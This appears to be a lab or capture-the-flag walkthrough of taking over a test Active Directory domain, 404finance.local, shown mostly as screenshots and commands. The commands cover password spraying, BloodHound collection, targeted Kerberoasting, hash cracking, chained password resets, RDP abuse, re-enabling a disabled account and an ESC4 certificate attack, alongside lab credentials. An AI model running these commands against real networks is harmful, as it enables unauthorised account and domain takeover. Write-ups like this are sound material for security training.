Found a valid user.

![alt text](image-11.png)

## Initial Access

Exporting all the users.

```nxc smb 10.1.141.150 -u users.txt -p pass.txt --continue-on-success```

![alt text](image-12.png)

Exfiltrating Bloodhound data from `Bloodhound-Python`.

```bloodhound-python -u Karl.Hackermann -p 'Password123!!' -d '404finance.local' -ns 10.1.141.150 -c ALL --zip --dns-tcp```

![alt text](image-13.png)

#### `Karl Hackkermann` has `GenericWrite` access over `Tom Reboot`

![alt text](image-14.png)

Got `Tom Reboot` hash by using Targetted Kerberoasting. 

![alt text](image-15.png)

#### Cracking the Hash

![alt text](image-17.png)

```john k_hash.txt -w=/usr/share/wordlists/rockyou.txt```

![alt text](image-16.png)

#### `Tom Reboot` has `ForceChangePassword` access over `Robert Graef`

![alt text](image-18.png)

```net rpc password "robert.graef" "newP@ssword2022" -U "404finance.local"/"tom.reboot"%"P@ssw0rd123" -S 10.1.141.150```

![alt text](image-19.png)

#### Here we now have an issue. `Robert` has many privileges around `10` of them. 6 of them are useless and 4 of them are worth looking at.

![alt text](image-20.png)

1. `Robert Graef` has `AddMember` privilege over `Remote Desktop User` group.

![alt text](image-21.png)

![alt text](image-22.png)

```xfreerdp3 /v:10.1.141.150:3389 /u:'robert.graef' /p:'newP@ssword2022' /cert:ignore```

![alt text](image-23.png)

![alt text](image-24.png)

Found Nothing Serious in here.

2. `Robert Graef` has `ForceChangePassword` privilege over `Melania Kunz` user.

```net rpc password "melanie.kunz" "newP@ssword2022" -U "404finance.local"/"robert.graef"%"newP@ssword2022" -S 10.1.141.150```

![alt text](image-25.png)

3. `Robert Graef` has `ForceChangePassword` privilege over `Nina Inkasso` user.

```net rpc password "nina.inkasso" "newP@ssword2022" -U "404finance.local"/"robert.graef"%"newP@ssword2022" -S 10.1.141.150```

![alt text](image-26.png)

4. `Robert Graef` has `ForceChangePassword` privilege over `Jan Tresor` group.

```net rpc password "jan.tresor" "newP@ssword2022" -U "404finance.local"/"robert.graef"%"newP@ssword2022" -S 10.1.141.150```

![alt text](image-27.png)

#### Now i am adding all users in RDP user groups.

![alt text](image-28.png)

```xfreerdp3 /v:10.1.141.150:3389 /u:'melanie.kunz' /p:'newP@ssword2022' /cert:ignore```

![alt text](image-30.png)

```xfreerdp3 /v:10.1.141.150:3389 /u:'nina.inkasso' /p:'newP@ssword2022' /cert:ignore```

![alt text](image-29.png)

```xfreerdp3 /v:10.1.141.150:3389 /u:'jan.tresor' /p:'newP@ssword2022' /cert:ignore```

![alt text](image-31.png)

As `Jan` found something in `Recycle Bin`. 

![alt text](image-32.png)

![alt text](image-33.png)

#### All Email Attachments

![alt text](image-34.png)

Found `Daniel` user password

![alt text](image-35.png)

![alt text](image-36.png)

rockyou.txt reference

![alt text](image-37.png)

If this is true i have a few intuition that we might have to enable the user to move forward with the Privilege Escalation.

![alt text](image-38.png)

We can now log in as `Daniel.Hoffman` as we know the password.

![alt text](image-39.png)

![alt text](image-40.png)

### Shell as `Daniel.Hoffman`.

![alt text](image-41.png)

![alt text](image-42.png)

## Privilege Escalation

`Daniel.Hoffman` has `ForcePasswordChange` rights over `webadmin`.

![alt text](image-43.png)

#### Changing the password of `webadmin`

```net rpc password "webadmin" "newP@ssword2022" -U "404finance.local"/"daniel.hoffmann"%'RemoteAccess!2024' -S 10.1.141.150```

![alt text](image-44.png)

Added `Webadmin` to RDP group with the help of `Robert.Graef`, and took RDP as webadmin.

```net rpc group addmem "REMOTE DESKTOP USERS" "webadmin" -U "404finance.local"/"robert.graef"%"newP@ssword2022" -S 10.1.141.150```

```xfreerdp3 /v:10.1.141.150:3389 /u:'webadmin' /p:'newP@ssword2022' /cert:ignore```

![alt text](image-45.png)

![alt text](image-46.png)

As we can see we were unable to get into the `inetpub` folder due to permission issue, but after `webadmin` authentication we successfully has access. 

![alt text](image-47.png)

We have already interacted with port 80, but in the nmap i didn't find port 5000 running let's access the page.

![alt text](image-48.png)

![alt text](image-49.png)

Transferred the files into temp folder, now i will download it through `Daniel` winrm login.

![alt text](image-50.png)

![alt text](image-51.png)

![alt text](image-52.png)

`unzip` tool failed

![alt text](image-53.png)

Zip file is password protected. We will use `7z2john`.

![alt text](image-54.png)

`7z2john` failed so moved to `zip2john`.

![alt text](image-55.png)

![alt text](image-56.png)

Rockyou.txt failed.

![alt text](image-58.png)

our `pass.txt` file also failed.

![alt text](image-60.png)

What worked!

We created a custom worlist using `cewl`.

![alt text](image-59.png)

![alt text](image-57.png)

File unzipped Successfully.

![alt text](image-61.png)

Found password for `svc.services` user in the dat file.

![alt text](image-62.png)

As we suspected, the account is disabled.

![alt text](image-63.png)

We have to enable the user, let's check the `bloodhound` to find anything fruitful.

Funny `robert.graef` has `WriteAccountRestrictions` over `svc.services`.

![alt text](image-64.png)

This article can help me enable `svc.services` user. ![Hck]Hacking Articles(https://www.hackingarticles.in/active-directory-penetration-testing-with-bloodyad/#:~:text=Enabling%20User%20Account)

![alt text](image-65.png)

```bloodyAD --host DC-404.404finance.local -d 404finance.local -u robert.graef -p 'newP@ssword2022' remove uac svc.services -f ACCOUNTDISABLE```

![alt text](image-66.png)

### Starting of Certificate Attack

```certipy-ad find -u svc.services -p 'S3rv1cePower2024!' -dc-ip 10.1.141.150 -target-ip 10.1.141.150 -vulnerable -enable -stdout -debug```

![alt text](image-67.png)

ESC4 vulnerable

![alt text](image-68.png)

```certipy-ad template -u 'svc.services@404finance.local' -p 'S3rv1cePower2024!' -dc-ip 10.1.141.150 -template 'Vuln-ESC4' write-default-configuration```

![alt text](image-69.png)

```certipy-ad req -u 'svc.services@404finance.local' -p 'S3rv1cePower2024!' -dc-ip 10.1.141.150 -target 'DC-404.404finance.local' -ca '404finance-DC-404-CA' -template 'Vuln-ESC4' -upn 'administrator@404finance.local'```

![alt text](image-70.png)

![alt text](image-71.png)

Authenticating

Cert attack failed

---

Privilege Escalation 

![alt text](image-73.png)

![alt text](image-74.png)

![alt text](image-75.png)

![alt text](image-72.png)

![alt text](image-76.png)

![alt text](image-77.png)

![alt text](image-78.png)

![alt text](image-79.png)

![alt text](image-80.png)

![alt text](image-81.png)

Replace current file with the our malicious file

![alt text](image-82.png)

![alt text](image-83.png)

![alt text](image-84.png)

![alt text](image-85.png)

![alt text](image-86.png)

![alt text](image-87.png)